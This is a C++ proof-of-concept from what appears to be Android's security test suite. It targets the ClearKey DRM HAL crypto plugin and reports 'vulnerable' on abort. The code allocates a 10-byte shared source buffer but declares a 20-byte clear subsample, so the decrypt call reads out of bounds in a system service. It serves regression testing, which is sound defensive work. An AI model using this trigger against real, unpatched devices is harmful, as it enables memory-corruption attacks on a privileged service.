/**
 * Copyright (C) 2019 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

#include <android/hardware/drm/1.0/ICryptoPlugin.h>
#include <android/hardware/drm/1.0/types.h>
#include <android/hardware/drm/1.1/ICryptoFactory.h>
#include <android/hardware/drm/1.1/IDrmFactory.h>
#include <android/hardware/drm/1.1/IDrmPlugin.h>
#include <android/hardware/drm/1.1/types.h>
#include <android/hidl/allocator/1.0/IAllocator.h>
#include <hidl/HidlSupport.h>
#include <unistd.h>
#include <utils/Log.h>

#include "../includes/common.h"

using android::hardware::drm::V1_0::BufferType;
using android::hardware::drm::V1_0::DestinationBuffer;
using android::hardware::drm::V1_0::ICryptoPlugin;
using android::hardware::drm::V1_0::IDrmPlugin;
using android::hardware::drm::V1_0::Mode;
using android::hardware::drm::V1_0::Pattern;
using android::hardware::drm::V1_0::SharedBuffer;
using android::hardware::drm::V1_0::Status;
using android::hardware::drm::V1_0::SubSample;
using android::hardware::drm::V1_1::ICryptoFactory;
using android::hardware::drm::V1_1::IDrmFactory;

using ::android::sp;
using android::hardware::hidl_array;
using android::hardware::hidl_memory;
using android::hardware::hidl_string;
using android::hardware::hidl_vec;
using android::hidl::allocator::V1_0::IAllocator;

sp<IDrmPlugin> drm_plugin;
sp<ICryptoPlugin> crypto_plugin;
hidl_vec<uint8_t> session_id;

void drm_create_plugin_cb(Status status, const sp<IDrmPlugin>& drmPlugin) {
  drm_plugin = drmPlugin;
}

void crypto_create_plugin_cb(Status status,
                             const sp<ICryptoPlugin>& cryptoPlugin) {
  crypto_plugin = cryptoPlugin;
}

void drm_open_session_cb(Status status, hidl_vec<uint8_t> sessionId) {
  session_id = sessionId;
}

void crypto_decrypt_cb(Status, uint32_t bytesWritten,
                       const hidl_string& detailedError) {}

static void handler(int) {
  ALOGI("Good, the test condition has been triggered");
  exit(EXIT_VULNERABLE);
}

int main() {
  signal(SIGABRT, handler);

  sp<ICryptoFactory> crypto_factory = ICryptoFactory::getService("clearkey");
  if (crypto_factory == nullptr) {
    ALOGE("crypto_factory null\n");
    exit(EXIT_FAILURE);
  }

  sp<IDrmFactory> drm_factory = IDrmFactory::getService("clearkey");
  if (drm_factory == nullptr) {
    ALOGE("drm_factory null\n");
    exit(EXIT_FAILURE);
  }
  ALOGD("crypto_factory: %p, drm_factory: %p\n", crypto_factory.get(),
        drm_factory.get());

  hidl_array<uint8_t, 16> uuid{(uint8_t[16]){0x10, 0x77, 0xEF, 0xEC, 0xC0, 0xB2,
                                             0x4D, 0x02, 0xAC, 0xE3, 0x3C, 0x1E,
                                             0x52, 0xE2, 0xFB, 0x4B}};
  drm_factory->createPlugin(uuid, "test123", drm_create_plugin_cb);
  ALOGD("drm_plugin: %p\n", drm_plugin.get());
  drm_plugin->openSession(drm_open_session_cb);
  ALOGD("session_id: %d, %d, %d, %d, size: %d\n", session_id[0], session_id[1],
        session_id[2], session_id[3], (int)session_id.size());

  crypto_factory->createPlugin(uuid, session_id, crypto_create_plugin_cb);
  ALOGD("crypto_plugin: %p\n", crypto_plugin.get());

  hidl_memory source_mem;
  hidl_memory dest_mem;

  sp<IAllocator> ashmemAllocator = IAllocator::getService("ashmem");
  ashmemAllocator->allocate(10, [&](bool success, const hidl_memory& mem) {
    if (!success) {
      ALOGE("failed first alloc\n");
      exit(EXIT_FAILURE);
    }
    source_mem = mem;
  });

  ashmemAllocator->allocate(0x40014, [&](bool success, const hidl_memory& mem) {
    if (!success) {
      ALOGE("failed second alloc\n");
      exit(EXIT_FAILURE);
    }
    dest_mem = mem;
  });

  crypto_plugin->setSharedBufferBase(source_mem, 1001);
  crypto_plugin->setSharedBufferBase(dest_mem, 1002);

  hidl_array<uint8_t, 16> keyid{
      (uint8_t[16]){0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                    0x00, 0x00, 0x00, 0x00, 0x00, 0x00}};
  hidl_array<uint8_t, 16> iv{(uint8_t[16]){0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                           0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                           0x00, 0x00, 0x00, 0x00}};

  Pattern pattern = {0, 0};
  std::vector<SubSample> ss;
  SubSample subSample;
  subSample.numBytesOfClearData = 20;
  subSample.numBytesOfEncryptedData = 0;
  ss.push_back(subSample);

  SharedBuffer source = {.bufferId = 1001, .offset = 0, .size = 10};
  DestinationBuffer destination = {
      .type = BufferType::SHARED_MEMORY,
      .nonsecureMemory = {.bufferId = 1002, .offset = 0x40000, .size = 20},
      .secureMemory = nullptr};
  crypto_plugin->decrypt(false, keyid, iv, Mode::UNENCRYPTED, pattern,
                         hidl_vec<SubSample>(ss), source, 0, destination,
                         crypto_decrypt_cb);

  return EXIT_SUCCESS;
}
